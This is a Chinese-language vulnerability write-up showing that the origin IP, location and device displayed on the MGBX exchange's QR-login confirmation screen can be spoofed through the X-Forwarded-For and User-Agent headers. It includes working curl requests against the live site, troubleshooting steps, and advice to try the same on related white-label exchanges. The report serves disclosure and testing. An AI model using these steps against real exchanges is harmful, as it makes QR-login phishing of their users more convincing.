# 扫码登录确认页「登录来源」可被二维码生成方伪造（MGBX /uc/p/oauth，白标交易所同栈）

## 一、结论

App 扫码登录时，手机端确认弹窗会展示该二维码的「登录来源」：
- `ip` —— 发起这次网页登录的 IP
- `address` —— 上面 IP 的归属地（国家:省:城市）
- `device` —— 发起登录的设备名

用户靠这三个值判断「是不是我本人正在电脑上登录」。实测这三个值**全部由生成二维码的一方控制**：

| 展示字段 | 数据来源 | 是否可由攻击者控制 |
|---|---|---|
| `ip` | 请求头 `X-Forwarded-For` | 是（任意值，`X-Real-IP` 反而不被采信） |
| `address` | 服务端用上面那个 ip 做归属地反查 | 是（改 IP 即改归属地） |
| `device` | 请求头 `User-Agent` | 是（任意字符串）<br>`generate-qr?device=` 查询参数被忽略 |

影响：受害者看到的是一次「来自自己所在城市、与自己同型号手机」的登录，最关键的异常信号被抹掉，扫码登录钓鱼 / 登录 CSRF 的成功率显著上升。
局限：本缺陷不改变票据状态（仍 `PENDING`），本身不签发会话；所以是**安全提示信号失效**，定级 low。

## 二、前置条件

1. `/uc/p/oauth/generate-qr` 与 `/uc/p/oauth/qr-msg` 均为匿名 `permitAll`，零账号零 Cookie。
2. 公共头（换站需重新从前端 JS / App 抓包取值）：
   ```
   version: 1.6.5
   platform: web
   tenantId: 4
   ```
3. 受害者使用目标 App（实测 MGBX `com.mgbx.global` 1.6.5）扫码。
4. 全程 `curl --noproxy '*'` 直连；本环境对目标经代理会出现 TLS/改写类假阴性。走 CDN 时用 `--resolve` 或 `Host` 钉住，并与源站直连做响应比对，确认边缘没有覆写 XFF。

## 三、复现

### 步骤 1：生成二维码时注入来源头

```bash
curl -sS --noproxy '*' 'https://www.mgbx.com/uc/p/oauth/generate-qr?device=foo' \
  -H 'version: 1.6.5' -H 'platform: web' -H 'tenantId: 4' \
  -H 'User-Agent: VictimPhone Android 14' \
  -H 'X-Forwarded-For: 8.8.4.4'
```

响应：

```json
{"code":0,"msg":"success","data":"8a70b8a8-5c9c-4b5e-aeb3-9e86629e6c01"}
```

`data` 即 uuid，也就是二维码内容对应的票据 id。

### 步骤 2：读取扫码端将展示的「登录来源」

```bash
curl -sS --noproxy '*' \
  'https://www.mgbx.com/uc/p/oauth/qr-msg?uuid=8a70b8a8-5c9c-4b5e-aeb3-9e86629e6c01' \
  -H 'version: 1.6.5' -H 'platform: web' -H 'tenantId: 4'
```

响应（200 / 192B）：

```json
{"code":0,"msg":"success","data":{
  "uuid":"8a70b8a8-5c9c-4b5e-aeb3-9e86629e6c01",
  "ip":"8.8.4.4",
  "address":"United States of America:California:Mountain View",
  "device":"VictimPhone Android 14"
}}
```

**判据**：`ip` == 注入的 XFF；`address` == 该 IP 的归属地；`device` == 注入的 UA。
这三项就是 App 确认页渲染的内容（见步骤 4 静态证据）。

### 步骤 3：对照实验（确定哪个头/参数真的被采信）

| 改动 | 结果 | 说明 |
|---|---|---|
| 只加 `X-Real-IP: 198.51.100.9` | `ip` 仍为真实出口 `213.165.37.239` | 该头被忽略 |
| 改 `?device=foo` 查询参数 | `device` 仍取 UA | 查询参数被忽略 |
| 加 `X-Forwarded-For: 8.8.4.4` | `ip=8.8.4.4`、归属地随之变成美国加州 | 唯一生效点 |

### 步骤 4：票据状态不受影响

```bash
curl -sS --noproxy '*' \
  'https://www.mgbx.com/uc/p/oauth/check-login?uuid=8a70b8a8-5c9c-4b5e-aeb3-9e86629e6c01'
```

```json
{"code":0,"data":{"status":"PENDING","confirmData":null,"tokenInfo":null}}
```

仍为 `PENDING` ⇒ 本缺陷不产生会话，只让用户侧的环境一致性判断失效。**不要按会话接管报高危。**

### 步骤 5：静态确认 App 确实消费了这三个字段

从 App 包（MGBX: `com.mgbx.global`）反编译产物中确认：

- `biz/api/user_service.dart`
  - `getQrInfo(uuid)` → `GET {ucBase}/oauth/qr-msg?uuid=…`
  - `scanCallback(uuid, authorize)` → `POST {ucPath}/user/scan-callback`
- `views/pages/qr_scan/controller/qr_scan_notifier.dart`：扫码页取 `getQrInfo` 后进入确认流程
- `views/pages/qr_scan/view/web_login_result.dart`：第 580 / 773 / 965 行分别读取响应字段 `"ip"` / `"address"` / `"device"`，并用 l10n `S::scan_web_login_tips`（扫码登录提示）渲染

**证伪条件**：若目标 App 的确认页并不展示这三字段（或只展示服务端另行获取的真实来源），则此判断不成立。静态未做真机 UI 截图，只看代码路径。

## 四、失败时的常见原因

1. **拿到真实出口 IP 而不是注入值** —— 只设了 `X-Real-IP` / `X-Real-Ip` / `Forwarded`；本栈只认 `X-Forwarded-For`。
2. **`device` 无法控制** —— 去改了 `device=` 查询参数；实际取自 `User-Agent`，要改 UA。
3. **401 / 500 / 落到别的业务分支** —— 缺 `version` / `platform` / `tenantId` 三头，或值不对（换站必须重新抓取）。
4. **全阴性（回显真实 IP 或请求失败）** —— 经平台代理 / CDN 导致 XFF 被覆写或 TLS 失败；改 `--noproxy '*'` 直连，必要时 `--resolve` 钉源站。
5. **`address` 为空** —— 服务端归属地库对某些内网/保留段无记录；改用公网 IP（如 `8.8.4.4`）验证。

## 五、延伸用法

同栈白标交易所（`/uc/p/oauth/generate-qr` → `qr-msg`）可照此三步直接验；只要 `qr-msg` 回吐的 `ip`/`address`/`device` 与注入值一致，即可判定该站的「扫码登录来源展示」同样不可信。
若目标是安全研究靶场，可进一步配合社工场景评估扫码登录钓鱼成功率，但不要在没有授权的情况下对真实用户投放二维码。